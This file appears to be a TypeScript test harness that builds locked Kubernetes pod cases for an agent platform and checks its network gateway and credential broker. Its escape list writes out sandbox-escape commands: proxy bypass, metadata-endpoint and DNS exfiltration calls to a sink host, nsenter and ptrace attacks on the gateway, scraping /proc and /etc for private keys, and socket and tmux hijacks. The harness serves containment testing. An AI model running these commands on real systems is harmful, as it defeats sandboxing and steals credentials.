/**
 * One gate case as the worker would start it: the grant compiled from the plugin's own `podAccess`, and the pod's env
 * taken from the real Job spec, so the gate cannot drift from a run pod (ADR 0107).
 */
import { randomUUID } from 'node:crypto';
import { mkdir, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import type { AgentPackage } from '../../packages/plugin-sdk/src/agent';
import type { AgentCredentialType } from '../../packages/plugin-sdk/src/agent';
import type { ProviderPackage, PluginDeps } from '../../packages/plugin-sdk/src/plugins';
import { parsePodAccess } from '../../packages/core/src/providers/host';
import { alwaysReachable, networkPolicyOf } from '../../packages/core/src/runners/network-policy';
import type { AlwaysReachable } from '../../packages/core/src/gateway/policy';
import { createRunCa } from '../../packages/core/src/broker/ca';
import {
  compileGrant,
  grantHosts,
  grantSecretName,
  hashProxyKey,
  newCollectKey,
  newPlaceholder,
  newProxyKey,
  type CompiledGrant,
  type Grant,
  type GrantPartKey,
  type GrantSubject,
} from '../../packages/core/src/broker/grant';
import { FileGrantBackend, GrantWriter } from '../../packages/core/src/broker/grant-store';
import {
  BROKER_CA_KEY,
  BROKER_PROXY_URL_KEY,
  REPO_URL_KEY,
  SETUP_CONTAINER,
  WORKSPACE_TOKEN_KEY,
  buildRunJob,
  buildSetupTestJob,
  type RunJobInput,
} from '../../packages/core/src/kube/job-spec';
import { REFUSAL_PROBE } from '../../packages/plugin-sdk/src/testkit/broker-gate';
import type {
  AgentGateCase,
  EmptyGateCase,
  GateCase,
  GateCommand,
  GateGitRepo,
} from '../../packages/plugin-sdk/src/testkit/broker-gate';
import { FETCH_TOOLS_CONTAINER, GATEWAY_CONTAINER } from '../../packages/core/src/kube/gateway';
import { ALLOWED_HOST, SINK_ADDRESS } from './hosts';
import type { RunnerNetworkAccess } from '../../packages/contracts/src';
import { BLOCKED_HOST, UNTRUSTED_MARK } from './check';

/** The repository the gate adds for a board case's pod to clone: public, on no plugin's host. */
export const GATE_REPO: GateGitRepo = {
  host: 'code.gate.test',
  path: 'gate/board',
  credentialKey: null,
  username: 'gate',
};

const AUTHORIZED_BY = 'gate-user';

/** The fake hosts are on loopback, which the pod proxy refuses unless it is opened, as for the broker. */
const ALLOW_CIDRS = ['127.0.0.0/8', '::1/128'];

/** Longest one command may run, and the whole setup script. */
const COMMAND_SECONDS = 60;
const SETUP_SECONDS = 600;

export interface BuiltCase {
  id: string;
  /**
   * `setup` runs a setup-test Job; an agent case is a run Job that starts, then one that resumes; `none` runs no pod.
   * `shell-start` and `shell-resume` are a code case's run Jobs: its read command is run in shells of the live session.
   * The `locked` ones are None or Limited pods behind a gateway: a code case's run Job with a setup script, and an
   * agent case's start and resume.
   */
  phase:
    | 'setup'
    | 'start'
    | 'resume'
    | 'none'
    | 'shell-start'
    | 'shell-resume'
    | 'locked'
    | 'locked-start'
    | 'locked-resume';
  /** Relative to the state dir. */
  dir: string;
  /** A code case's run pods, which follow its setup pod. */
  shells?: BuiltCase[];
}

export interface CaseMeta {
  id: string;
  plugin: string;
  caseName: string;
  commands: string[];
  expectedRefusals: { method: string; path: string }[];
  /** An agent case: where each command's proof shows. A setup case prints its own verdicts instead. */
  evidence?: Record<string, { where: 'start' | 'resume' | 'requests' | 'answered'; text: string }>;
  /** A case behind the gateway: its network level. */
  locked?: 'none' | 'limited';
}

export interface BuildCaseInput {
  plugin: string;
  kind: 'code' | 'board';
  gateCase: GateCase<string>;
  provider: ProviderPackage;
  stateDir: string;
}

const base64 = (text: string): string => Buffer.from(text).toString('base64');

/** The shells of a run pod the smoke script reads in: the agent's own, and one like the attached terminal's. */
const RUN_SHELLS = ['agent_read', 'shell_read'] as const;

/** A setup script that runs each command, bounded, and prints `gate: <name> ok|FAIL`. */
function setupScript(commands: [string, GateCommand][]): string {
  const calls = commands.map(([name, c]) => `gate_run ${name} ${base64(c.run)} ${base64(c.expect)}`);
  return `gate_run() {
  local out
  echo "gate: start $1"
  printf '%s' "$2" | base64 -d > "/tmp/gate-$1.sh"
  out="$(timeout ${COMMAND_SECONDS} bash "/tmp/gate-$1.sh" 2>&1)"
  printf '%s\\n' "$out" | tail -n 20 | sed 's/^/gate-out| /'
  if grep -qF -- "$(printf '%s' "$3" | base64 -d)" <<< "$out"; then echo "gate: $1 ok"; else echo "gate: $1 FAIL"; fi
}
${calls.join('\n')}
`;
}

const deps = (config: Record<string, unknown>): PluginDeps => ({
  config,
  fetch: () => Promise.reject(new Error('the gate gives a plugin no network')),
  now: () => new Date(),
  publicOrigin: 'https://desk.gate.test',
  log: { warn: () => undefined },
});

const POD = {
  cpuRequest: '1',
  cpuLimit: '2',
  memoryRequest: '1Gi',
  memoryLimit: '4Gi',
  ephemeralStorageLimit: '4Gi',
  workspaceSizeLimit: '1Gi',
};

/** The worker writes a collect key when the access declares either kind of reply. */
const collects = (c: CompiledGrant): boolean => c.commentReplies.length + c.changeRequestReplies.length > 0;

/** Compiled access as the worker stores it for one pod: a grant the broker reads, and the pod's proxy and CA. */
async function writeGrant(o: { compiled: CompiledGrant; subject: GrantSubject; stateDir: string }) {
  const orgId = randomUUID();
  const projectId = randomUUID();
  const subjectId = randomUUID();
  const proxyKey = newProxyKey();
  const ca = await createRunCa({ clock: { now: () => new Date() }, validForMs: 3_600_000 });
  const grant: Grant = {
    version: 1,
    orgId,
    projectId,
    subject: o.subject,
    subjectId,
    routes: o.compiled.routes,
    values: o.compiled.values,
    placeholders: o.compiled.placeholders,
    proxyKeySha256: hashProxyKey(proxyKey),
    // As the worker writes it when collecting is on: the broker keeps the ids of the comments the pod creates, and the
    // links of the change requests it opens.
    ...(collects(o.compiled) ? { collectKey: newCollectKey() } : {}),
    ...(o.compiled.commentReplies.length > 0 ? { commentReplies: o.compiled.commentReplies } : {}),
    ...(o.compiled.changeRequestReplies.length > 0 ? { changeRequestReplies: o.compiled.changeRequestReplies } : {}),
    ca,
    createdAt: new Date().toISOString(),
  };
  await new GrantWriter(new FileGrantBackend(join(o.stateDir, 'grants'), 'agentdesk-broker')).write(grant);
  const secret: Record<string, string> = {
    [BROKER_PROXY_URL_KEY]: `http://${grantSecretName(orgId, o.subject, subjectId)}:${proxyKey}@127.0.0.1:3128`,
    [BROKER_CA_KEY]: ca.certPem,
  };
  return { grant, secret, orgId, projectId, subjectId };
}

type Job = ReturnType<typeof buildRunJob>;
type Container = NonNullable<NonNullable<Job['spec']>['template']['spec']>['containers'][number];

/** The init container of that name, which the Job must have. */
function initContainer(job: Job, name: string): Container {
  const found = job.spec?.template.spec?.initContainers?.find((c) => c.name === name);
  if (found === undefined) throw new Error(`the Job has no ${name} container`);
  return found;
}

/** The `-e` pairs of a Job's env, as the kubelet would give them to the container (default: the main one). */
function dockerEnv(job: Job, secret: Record<string, string>, id: string, container?: Container): string[] {
  const args: string[] = [];
  for (const e of (container ?? job.spec?.template.spec?.containers[0])?.env ?? []) {
    const key = e.valueFrom?.secretKeyRef?.key;
    // `$$` is the Job's escape for a literal `$`; the kubelet undoes it, so the gate does too.
    const value = key === undefined ? e.value?.replaceAll('$$', () => '$') : secret[key];
    if (value === undefined) throw new Error(`${id}: the Job reads ${e.name}, which the gate has no value for`);
    args.push('-e', `${e.name}=${value}`);
  }
  return args;
}

/** What the smoke script gives one pod: its env, its workspace token file and its run CA. */
const argsFile = (args: string[]): string => args.map((a) => `${a}\0`).join('');

async function writePod(dir: string, args: string[], secret: Record<string, string>): Promise<void> {
  await mkdir(dir, { recursive: true });
  await writeFile(join(dir, 'args'), argsFile(args));
  await writeFile(join(dir, 'token'), secret[WORKSPACE_TOKEN_KEY] ?? '');
  await writeFile(join(dir, 'ca.crt'), secret[BROKER_CA_KEY] ?? '');
}

/** `grant.json` holds the case's first grant, `grants.json` every one. */
async function writeCase(dir: string, meta: CaseMeta, grants: [Grant, ...Grant[]]): Promise<void> {
  await mkdir(dir, { recursive: true });
  await writeFile(join(dir, 'case.json'), JSON.stringify(meta));
  await writeFile(join(dir, 'grant.json'), JSON.stringify(grants[0]), { mode: 0o600 });
  await writeFile(join(dir, 'grants.json'), JSON.stringify(grants), { mode: 0o600 });
}

/** What a case's pods are built from: the plugin's access, compiled and stored as one grant. */
async function prepareCase(o: BuildCaseInput, id: string) {
  const { gateCase } = o;
  const parts = o.provider.create(deps(gateCase.config));
  const ctx = {
    connectionId: 'gate-connection',
    externalId: 'gate-account',
    config: gateCase.config,
    credential: gateCase.credential,
  };
  const { repoPath, ticketRef, boardPath } = gateCase.run;
  const run = { repoPath, ticketRef, boardPath };
  const workspaceToken = gateCase.credential.workspaceToken ?? gateCase.credential.token ?? '';
  const declared =
    o.kind === 'code'
      ? await parts.code?.podAccess?.(ctx, { run, workspaceToken })
      : await parts.board?.podAccess?.(ctx, { run });
  const access = parsePodAccess(declared);
  if (access === null) throw new Error(`${id}: the plugin declared no pod access`);
  const partKey: GrantPartKey = o.kind;
  const compiled = compileGrant({ parts: [{ partKey, access }], run });

  // The broker reads "created" replies for run grants only, so a case that declares them gets one.
  const subject: GrantSubject = collects(compiled) ? 'run' : 'setup-test';
  const stored = await writeGrant({ compiled, subject, stateDir: o.stateDir });

  const code = o.kind === 'code' ? parts.code : undefined;
  if (o.kind === 'code' && repoPath === null) throw new Error(`${id}: a code case needs a repository`);
  // A code case clones the address the plugin gives a run; a board case clones the gate's own public repository.
  const repoUrl =
    code && repoPath !== null
      ? await code.repoUrl(ctx, { repoPath })
      : `https://${GATE_REPO.host}/${GATE_REPO.path}.git`;
  const first = access.env[0];
  const named = first !== undefined && 'credentialId' in first ? first.credentialId : access.credentials[0]?.id;
  const credential = o.kind === 'code' ? named : undefined;
  const tokenPlaceholder =
    (credential === undefined ? undefined : compiled.placeholders[`${partKey}:${credential}`]) ?? newPlaceholder();
  const secret: Record<string, string> = {
    [REPO_URL_KEY]: repoUrl,
    [WORKSPACE_TOKEN_KEY]: tokenPlaceholder,
    ...stored.secret,
  };
  const broker = {
    placeholderEnv: [...compiled.env, ...compiled.vars],
    hosts: grantHosts(compiled.routes),
    allowCidrs: ALLOW_CIDRS,
  };
  return { access, partKey, run, compiled, stored, code, repoUrl, secret, broker };
}

type Prepared = Awaited<ReturnType<typeof prepareCase>>;
type CodeSide = NonNullable<Prepared['code']>;

/** A code case's run Job. */
function codeRunInput(c: Prepared, code: CodeSide, o: { resume: boolean; setupScript: string | null }): RunJobInput {
  return {
    runId: c.stored.subjectId,
    orgId: c.stored.orgId,
    projectId: c.stored.projectId,
    image: 'runner',
    prompt: 'gate',
    checkoutRef: 'main',
    credentialEnvKeys: [],
    gitUsername: code.gitCredentialUsername(),
    gitHost: new URL(c.repoUrl).host,
    cliTokenEnvName: code.cliTokenEnvName(),
    runnerTools: code.runnerTools ?? [],
    maxTurns: null,
    agentEnv: [],
    deadlineSeconds: SETUP_SECONDS,
    resume: o.resume,
    botName: 'agentdesk',
    botEmail: 'agentdesk@example.test',
    author: { name: AUTHORIZED_BY, email: `${AUTHORIZED_BY}@example.test`, authorizedBy: AUTHORIZED_BY },
    setupTimeoutSeconds: SETUP_SECONDS,
    setupScript: o.setupScript,
    pod: POD,
    broker: c.broker,
  };
}

export async function buildCase(o: BuildCaseInput): Promise<BuiltCase> {
  const { gateCase } = o;
  const id = `${o.plugin}--${gateCase.name}`;
  const dir = join('cases', id);
  const out = join(o.stateDir, dir);
  await mkdir(out, { recursive: true });

  const prepared = await prepareCase(o, id);
  const { stored, code, repoUrl, secret, broker } = prepared;
  const commands: [string, GateCommand][] = [
    ...Object.entries(gateCase.commands),
    ...(gateCase.extra ?? []).map((c, i): [string, GateCommand] => [`extra-${i + 1}`, c]),
  ];
  const job = buildSetupTestJob({
    setupTestId: stored.subjectId,
    orgId: stored.orgId,
    projectId: stored.projectId,
    image: 'runner',
    checkoutRef: 'main',
    script: setupScript(commands),
    setupTimeoutSeconds: SETUP_SECONDS,
    botName: 'agentdesk',
    botEmail: 'agentdesk@example.test',
    gitUsername: code?.gitCredentialUsername() ?? GATE_REPO.username,
    gitHost: new URL(repoUrl).host,
    cliTokenEnvName: code?.cliTokenEnvName() ?? 'GATE_TOKEN',
    pod: POD,
    broker,
  });

  const args = dockerEnv(job, secret, id);

  // A code case's CLI must also sign in from a run pod, on a start and on a resume.
  const read = o.kind === 'code' ? gateCase.commands.issue_read : undefined;
  const meta: CaseMeta = {
    id,
    plugin: o.plugin,
    caseName: gateCase.name,
    commands: [
      ...commands.map(([name]) => name),
      ...(read ? ['start', 'resume'].flatMap((p) => RUN_SHELLS.map((s) => `${p}_${s}`)) : []),
    ],
    expectedRefusals: gateCase.expectedRefusals ?? [],
  };
  // Only the gate hands the pod its collect key, so a command can ask the broker which comment ids it saw.
  if (stored.grant.collectKey !== undefined) args.push('-e', `GATE_COLLECT_KEY=${stored.grant.collectKey}`);
  // Only a run Job installs the plugin's tools; the gate fetched and checked them before the pod, which has no route out.
  const tools = code?.runnerTools ?? [];
  const toolsDir = ['-e', 'AGENTDESK_TOOLS_LOCAL_DIR=/tools'];
  if (tools.length > 0) args.push('-e', `AGENTDESK_RUNNER_TOOLS=${JSON.stringify(tools)}`, ...toolsDir);
  await writePod(out, args, secret);
  await writeCase(out, meta, [stored.grant]);
  if (!code || !read) return { id, phase: 'setup', dir };

  const shells: BuiltCase[] = [];
  for (const phase of PHASES) {
    const runJob = buildRunJob(codeRunInput(prepared, code, { resume: phase === 'resume', setupScript: null }));
    const podDir = join(dir, `shell-${phase}`);
    const podOut = join(o.stateDir, podDir);
    await writePod(podOut, [...dockerEnv(runJob, secret, id), ...(tools.length > 0 ? toolsDir : [])], secret);
    await writeFile(join(podOut, 'read.sh'), `${read.run}\n`);
    await writeFile(join(podOut, 'expect'), read.expect);
    shells.push({ id, phase: `shell-${phase}`, dir: podDir });
  }
  return { id, phase: 'setup', dir, shells };
}

/** What the gateway container of a locked pod gets: its env from the Job, and the policy as the worker writes it. */
async function writeGateway(
  dir: string,
  o: {
    job: Job;
    secret: Record<string, string>;
    id: string;
    access: RunnerNetworkAccess;
    always: AlwaysReachable[];
  },
): Promise<void> {
  const policy = networkPolicyOf(o.access, o.always);
  if (policy === null) throw new Error(`${o.id}: a locked pod has no policy at Full`);
  const env = dockerEnv(o.job, o.secret, o.id, initContainer(o.job, GATEWAY_CONTAINER));
  await writeFile(join(dir, 'gateway-args'), argsFile(env));
  await writeFile(join(dir, 'policy.json'), JSON.stringify(policy));
}

/** What a run that is set up correctly does: ticket, clone, push and pull request (T-20). */
const LOCKED_COMMANDS = new Set([
  'clone',
  'fetch',
  'push',
  'issue_read',
  'issue_comment',
  'change_read',
  'change_create',
  'change_edit',
  'change_comment',
]);

/** A command that ends by asking the broker's health port what it saw; a locked pod cannot reach that port. */
const ASKS_BROKER = / >\/dev\/null && curl [^&|;]*http:\/\/127\.0\.0\.1:3129(\/[a-z-]+)$/;

/** The shells of a locked run pod that read the ticket, named as `read_in_shells` prints them. */
const LOCKED_SHELLS = RUN_SHELLS.map((shell) => `locked_${shell}`);

/** Every attempt of the escape list: its name, and a command that exits 0 only when it got out. */
const ATTEMPTS: [string, string][] = [
  ['proxy-unset', 'env -u HTTP_PROXY -u HTTPS_PROXY -u http_proxy -u https_proxy curl -fsS "$GATE_BLOCKED_URL"'],
  [
    'proxy-changed',
    'HTTPS_PROXY="http://$GATE_SINK:8080" https_proxy="http://$GATE_SINK:8080" curl -fsS "$GATE_BLOCKED_URL"',
  ],
  ['env-empty', 'env -i PATH="$PATH" curl -fsS "$GATE_BLOCKED_URL"'],
  ['public-ipv4', 'curl -fsS --noproxy "*" http://93.184.216.34/'],
  ['public-ipv6', 'curl -fsS --noproxy "*" "http://[2606:2800:220:1:248:1893:25c8:1946]/"'],
  ['tcp-port', 'curl -fsS --noproxy "*" "http://$GATE_SINK:8080/escape"'],
  [
    'udp',
    `node -e 'const s=require("dgram").createSocket("udp4");s.on("message",()=>process.exit(0));s.send("x",5353,process.env.GATE_SINK);setTimeout(()=>process.exit(1),3000)'`,
  ],
  [
    'dns-direct',
    `node -e 'const r=new (require("dns").promises.Resolver)({timeout:2000,tries:1});r.setServers([process.env.GATE_SINK]);r.resolve4("direct.gate.test").then((a)=>process.exit(a.includes("${SINK_ADDRESS}")?0:1),()=>process.exit(1))'`,
  ],
  [
    'dns-name',
    `node -e 'const r=new (require("dns").promises.Resolver)({timeout:2000,tries:1});r.setServers([process.env.GATE_SINK]);r.resolve4("gate-exfil-data.${BLOCKED_HOST}").then((a)=>process.exit(a.includes("${SINK_ADDRESS}")?0:1),()=>process.exit(1))'`,
  ],
  ['metadata', 'curl -fsS --noproxy "*" http://169.254.169.254/latest/meta-data/'],
  ['private-address', 'curl -fsS "http://$GATE_SINK/" || curl -fsS --noproxy "*" "http://$GATE_SINK/"'],
  [
    'broker-proxy-port',
    'curl -fsS --noproxy "" -x http://127.0.0.1:3128 "$GATE_BLOCKED_URL" || curl -fsS --noproxy "" -x "http://$GATE_SINK:3128" "$GATE_BLOCKED_URL"',
  ],
  [
    'broker-health-port',
    'curl -fsS --noproxy "*" -H "Authorization: Bearer $GATE_COLLECT_KEY" http://127.0.0.1:3129/comment-ids || curl -fsS --noproxy "*" "http://$GATE_SINK:3129/healthz"',
  ],
  ['unshare', 'unshare -Urn curl -fsS --noproxy "*" "http://$GATE_SINK:8080/escape"'],
  // `[g]ateway`: the pattern must not find the shell that looks for it.
  [
    'nsenter-gateway',
    'for p in /proc/[0-9]*; do grep -qa "[g]ateway.mjs" "$p/cmdline" && nsenter -t "${p#/proc/}" -U -n --preserve-credentials curl -fsS --noproxy "*" "http://$GATE_SINK:8080/escape" && exit 0; done; exit 1',
  ],
  [
    'ptrace-gateway',
    'for p in /proc/[0-9]*; do grep -qa "[g]ateway.mjs" "$p/cmdline" && perl -e "$GATE_PTRACE" "${p#/proc/}" && exit 0; done; exit 1',
  ],
  // Signal 0 asks only whether a signal could be sent.
  [
    'kill-gateway',
    'for p in /proc/[0-9]*; do grep -qa "[g]ateway.mjs" "$p/cmdline" && kill -0 "${p#/proc/}" && exit 0; done; exit 1',
  ],
  ['ptrace-attached', 'perl -e "$GATE_PTRACE" "$GATE_ATTACHED"'],
  [
    'secrets',
    '{ env; cat /proc/[0-9]*/environ | tr "\\0" "\\n"; grep -rsh -D skip . /run /etc; } 2>/dev/null | grep -qE "BEGIN [A-Z ]*PRIVATE KEY|org-[0-9a-f-]+-grant-[0-9a-z-]+:[^@]+@|\\"always\\":\\["',
  ],
  [
    'replace-socket',
    'cd /run/agentdesk-gateway && { rm -f proxy.sock || mv proxy.sock old.sock || ln -sfn /tmp/x proxy.sock; }',
  ],
  ['host-header', 'curl -fsS -H "Host: $GATE_BLOCKED_HOST" "$GATE_CONTROL_URL"'],
  ['tls-name', 'curl -fsS --connect-to "$GATE_BLOCKED_HOST:443:$GATE_ALLOWED_HOST:443" "$GATE_BLOCKED_URL"'],
];

export const ESCAPE_ATTEMPTS: readonly string[] = ATTEMPTS.map(([name]) => name);
/** Only an attached terminal has a tmux client to take the place of. */
const DETACH_ATTEMPT = 'tmux-detach-client';
const ESCAPE_PLACES = ['setup', 'agent', 'terminal'] as const;

const quoted = (text: string): string => `'${text.replaceAll("'", () => `'\\''`)}'`;

/**
 * The escape list (ADR 0107), `/gate/escape.sh setup|agent|terminal` in a locked case's pods. An attempt passes only
 * when it fails and the allowed call answers before and after it, so a dead network cannot pass. A person checking a
 * real cluster runs the same script (docs/runbooks/network-access-cluster-check.md).
 */
export const ESCAPE_SCRIPT = `#!/bin/bash
# escape.sh setup|agent|terminal. Env: GATE_SINK, the address of a server only a way round the lock can reach
# (HTTP on 80 and 8080, DNS on UDP 53, a UDP echo on 5353). Defaults: the gate's own allowed and blocked sites.
where="$1"
: "\${GATE_SINK:?}"
export GATE_SINK
export GATE_ALLOWED_HOST="\${GATE_ALLOWED_HOST:-${ALLOWED_HOST}}"
export GATE_BLOCKED_HOST="\${GATE_BLOCKED_HOST:-${BLOCKED_HOST}}"
export GATE_CONTROL_URL="\${GATE_CONTROL_URL:-https://$GATE_ALLOWED_HOST/control}"
export GATE_BLOCKED_URL="https://$GATE_BLOCKED_HOST/"
# PTRACE_ATTACH of the process given; its syscall number differs by machine.
case "$(uname -m)" in aarch64 | arm64) nr=117 ;; *) nr=101 ;; esac
export GATE_PTRACE="exit(syscall($nr, 16, \\$ARGV[0] + 0, 0, 0) == 0 ? 0 : 1)"
# A process that attached to the pod from outside the room: \`exec -a gate-attached sleep\`.
GATE_ATTACHED=''
for p in /proc/[0-9]*; do
  if grep -qa '[g]ate-attached' "$p/cmdline" 2> /dev/null; then GATE_ATTACHED="\${p#/proc/}"; fi
done
export GATE_ATTACHED

control() { timeout 20 curl -fsS -o /dev/null "$GATE_CONTROL_URL" > /dev/null 2>&1; }
say() { echo "gate: escape_\${where}_$1 $2"; }

attempt() {
  if ! control; then say "$1" 'FAIL control before'; return; fi
  if [ "$1" = ptrace-attached ] && [ -z "$GATE_ATTACHED" ]; then say "$1" 'FAIL no attached process'; return; fi
  if timeout -k 1 5 bash -c "$2" > /dev/null 2>&1; then say "$1" 'FAIL got out'; return; fi
  if ! control; then say "$1" 'FAIL control after'; return; fi
  say "$1" ok
}

${ATTEMPTS.map(([name, command]) => `attempt ${name} ${quoted(command)}`).join('\n')}

# Last: it replaces the terminal's tmux client with a command of its own.
if [ "$where" = terminal ]; then
  rm -f /tmp/gate-detach-ran /tmp/gate-detach-out
  if ! control; then
    say ${DETACH_ATTEMPT} 'FAIL control before'
  else
    tmux detach-client -E "curl -fsS -o /dev/null $GATE_BLOCKED_URL && : > /tmp/gate-detach-out; : > /tmp/gate-detach-ran"
    for _ in $(seq 1 50); do [ -e /tmp/gate-detach-ran ] && break; sleep 0.1; done
    if [ ! -e /tmp/gate-detach-ran ]; then say ${DETACH_ATTEMPT} 'FAIL did not run'
    elif [ -e /tmp/gate-detach-out ]; then say ${DETACH_ATTEMPT} 'FAIL got out'
    elif ! control; then say ${DETACH_ATTEMPT} 'FAIL control after'
    else say ${DETACH_ATTEMPT} ok; fi
  fi
fi
`;

/** The tools of a run through the gateway (T-19, BR-24, BR-28); `download` is a pinned tool's own address. */
function toolChecks(download: string | null): [string, string][] {
  const control = `https://${ALLOWED_HOST}/control`;
  const redirect = `https://${ALLOWED_HOST}/redirect`;
  return [
    ['tool_curl', `curl -fsS ${control} | grep -q gate-allowed`],
    [
      'tool_node',
      `node -e 'fetch("${control}").then((r)=>r.text()).then((t)=>process.exit(t.includes("gate-allowed")?0:1),()=>process.exit(1))'`,
    ],
    ['tool_npm', `test "$(npm view gate-pkg version --registry=https://${ALLOWED_HOST}/npm/)" = 1.0.0`],
    ['tool_untrusted_ca', `! curl -fsS --cacert /gate/other-ca.pem "${control}?${UNTRUSTED_MARK}"`],
    [
      'tool_redirect',
      `test "$(curl -sS -o /dev/null -w '%{http_code}' ${redirect})" = 302 && ! curl -fsSL ${redirect}`,
    ],
    ...(download === null
      ? []
      : [
          [
            'tool_download_blocked',
            `test "$(curl -sS ${quoted(download)})" = "Network access blocked: ${new URL(download).hostname}"`,
          ] as [string, string],
        ]),
  ];
}

const toolScript = (checks: [string, string][]): string =>
  checks
    .map(
      ([name, command]) =>
        `if bash -c ${quoted(command)} > /dev/null 2>&1; then echo "gate: ${name} ok"; else echo "gate: ${name} FAIL"; fi\n`,
    )
    .join('');

/**
 * A code case behind the gateway: the run Job of a None or Limited runner with the gate's commands as its setup script,
 * so they run in `setup`, and its session in `agent`.
 */
export async function buildLockedCase(o: BuildCaseInput & { level: 'none' | 'limited' }): Promise<BuiltCase> {
  const { gateCase, level } = o;
  const id = `${o.plugin}--${gateCase.name}--${level}`;
  const dir = join('cases', id);
  const out = join(o.stateDir, dir);
  await mkdir(out, { recursive: true });
  const prepared = await prepareCase(o, id);
  const { code, access, partKey, run, stored, secret } = prepared;
  if (!code) throw new Error(`${id}: only a code case is locked`);

  const outside: string[] = [];
  const commands = Object.entries(gateCase.commands)
    .filter(([name]) => LOCKED_COMMANDS.has(name))
    .map(([name, c]): [string, GateCommand] => {
      const asks = ASKS_BROKER.exec(c.run);
      if (asks === null) return [name, c];
      outside.push(`${name}_id\t${asks[1]}\t${c.expect}\n`);
      return [name, { run: c.run.replace(ASKS_BROKER, ' >/dev/null && echo gate-posted'), expect: 'gate-posted' }];
    });
  // Only a None pod has no rule for the download site.
  const download = level === 'none' ? (code.runnerTools?.[0]?.artifacts[0]?.url ?? null) : null;
  const tools = toolChecks(download);
  const job = buildRunJob({
    ...codeRunInput(prepared, code, {
      resume: false,
      setupScript: `${setupScript(commands)}bash /gate/tools.sh\nbash /gate/escape.sh setup\n`,
    }),
    locked: { allowCidrs: ALLOW_CIDRS.join(',') },
  });

  const collect = stored.grant.collectKey === undefined ? [] : ['-e', `GATE_COLLECT_KEY=${stored.grant.collectKey}`];
  await writePod(out, [...dockerEnv(job, secret, id), ...collect], secret);
  const setup = dockerEnv(job, secret, id, initContainer(job, SETUP_CONTAINER));
  await writeFile(join(out, 'setup-args'), argsFile([...setup, ...collect]));
  if ((code.runnerTools ?? []).length > 0) {
    // The gate's network has no route out: the step reads the files the script fetched, and checks them as ever.
    const fetch = dockerEnv(job, secret, id, initContainer(job, FETCH_TOOLS_CONTAINER));
    await writeFile(join(out, 'fetch-args'), argsFile([...fetch, '-e', 'AGENTDESK_TOOLS_LOCAL_DIR=/tools']));
  }
  await writeGateway(out, {
    job,
    secret,
    id,
    // The allowed site stands for a Gateway secret's at None, and for a rule at Limited.
    access:
      level === 'none'
        ? { level, allowedRules: [], allowPackageManagers: false }
        : { level, allowedRules: [ALLOWED_HOST], allowPackageManagers: true },
    always: [
      ...alwaysReachable([{ partKey, access, via: 'broker' }], run),
      ...(level === 'none' ? [{ host: ALLOWED_HOST, port: 443, paths: ['/**'], via: 'direct' as const }] : []),
    ],
  });
  if (outside.length > 0) {
    await writeFile(join(out, 'outside.tsv'), outside.join(''));
    await writeFile(join(out, 'collect-key'), stored.grant.collectKey ?? '');
  }
  const other = await createRunCa({ clock: { now: () => new Date() }, validForMs: 3_600_000 });
  await writeFile(join(out, 'other-ca.pem'), other.certPem);
  await writeFile(join(out, 'escape.sh'), ESCAPE_SCRIPT);
  await writeFile(join(out, 'tools.sh'), toolScript(tools));
  const read = gateCase.commands.issue_read;
  if (read) {
    await writeFile(join(out, 'read.sh'), `${read.run}\n`);
    await writeFile(join(out, 'expect'), read.expect);
  }

  const meta: CaseMeta = {
    id,
    plugin: o.plugin,
    caseName: gateCase.name,
    locked: level,
    commands: [
      ...commands.map(([name]) => name),
      ...outside.map((line) => line.split('\t')[0] ?? ''),
      ...tools.map(([name]) => name),
      ...ESCAPE_PLACES.flatMap((where) => ESCAPE_ATTEMPTS.map((name) => `escape_${where}_${name}`)),
      `escape_terminal_${DETACH_ATTEMPT}`,
      ...(read ? LOCKED_SHELLS : []),
    ],
    expectedRefusals: gateCase.expectedRefusals ?? [],
  };
  await writeCase(out, meta, [stored.grant]);
  return { id, phase: 'locked', dir };
}

export interface BuildAgentCaseInput {
  plugin: string;
  gateCase: AgentGateCase;
  pkg: AgentPackage;
  stateDir: string;
  /** Build it behind the gateway, at Limited. `repos`: the hosts of the repositories the spec serves. */
  locked?: { repos: string[] };
}

const PHASES = ['start', 'resume'] as const;

/** An agent case: the run Job that starts a session and the one that resumes it, each as the worker would build it. */
export async function buildAgentCase(o: BuildAgentCaseInput): Promise<BuiltCase[]> {
  const { gateCase } = o;
  const id = `${o.plugin}--${gateCase.name}${o.locked ? '--locked' : ''}`;
  // The repository the pod clones stands for the run's own; the others, such as a plugin marketplace, take a rule.
  const lockedRules = [...new Set((o.locked?.repos ?? []).map((h) => h.replace(/:\d+$/, '')))].filter(
    (host) => host !== GATE_REPO.host,
  );
  const runtime = o.pkg.create(deps(gateCase.config));
  const type = gateCase.method as AgentCredentialType;
  const baseUrl = gateCase.run.baseUrl ?? null;
  const credential = { type, value: gateCase.credential.value ?? '' };
  const access = parsePodAccess(runtime.podAccess?.({ credential, baseUrl }) ?? null);
  if (access === null) throw new Error(`${id}: the agent declared no pod access`);
  const envKey = runtime.credentialEnv(type);
  const noRepo = { repoPath: null, ticketRef: null, boardPath: null };
  const { commands } = gateCase;
  const { sign_in_and_turn: signIn, tool_call: toolCall, resume_turn: resumeTurn, plugin_install } = commands;

  const built: BuiltCase[] = [];
  const grants: Grant[] = [];
  for (const phase of PHASES) {
    // A resumed pod gets a new grant: new placeholders, proxy key and CA, on the same volume.
    const compiled = compileGrant({ parts: [{ partKey: 'agent', access }], run: noRepo });
    const stored = await writeGrant({ compiled, subject: 'run', stateDir: o.stateDir });
    grants.push(stored.grant);
    // A credential reaches the pod as the agent's variable holding a placeholder, or as a filled template (a sign-in
    // file). Both go in the run Secret.
    const keyed = envKey === null ? undefined : compiled.env.find((e) => e.name === envKey);
    if (envKey !== null && keyed === undefined) {
      throw new Error(`${id}: the pod access names another variable than ${envKey}`);
    }
    const credentialEnv = [...(keyed ? [keyed] : []), ...compiled.secretEnv];
    if (credentialEnv.length === 0) throw new Error(`${id}: nothing carries the credential into the pod`);
    const secret: Record<string, string> = {
      [REPO_URL_KEY]: `https://${GATE_REPO.host}/${GATE_REPO.path}.git`,
      [WORKSPACE_TOKEN_KEY]: newPlaceholder(),
      ...Object.fromEntries(credentialEnv.map((e) => [e.name, e.value])),
      ...stored.secret,
    };
    const input: RunJobInput = {
      runId: stored.subjectId,
      orgId: stored.orgId,
      projectId: stored.projectId,
      image: 'runner',
      prompt: signIn.run,
      checkoutRef: 'main',
      credentialEnvKeys: credentialEnv.map((e) => e.name),
      gitUsername: GATE_REPO.username,
      gitHost: GATE_REPO.host,
      cliTokenEnvName: 'GATE_TOKEN',
      // As the worker does for a run whose comment ids are not collected: an agent case has no code host to collect.
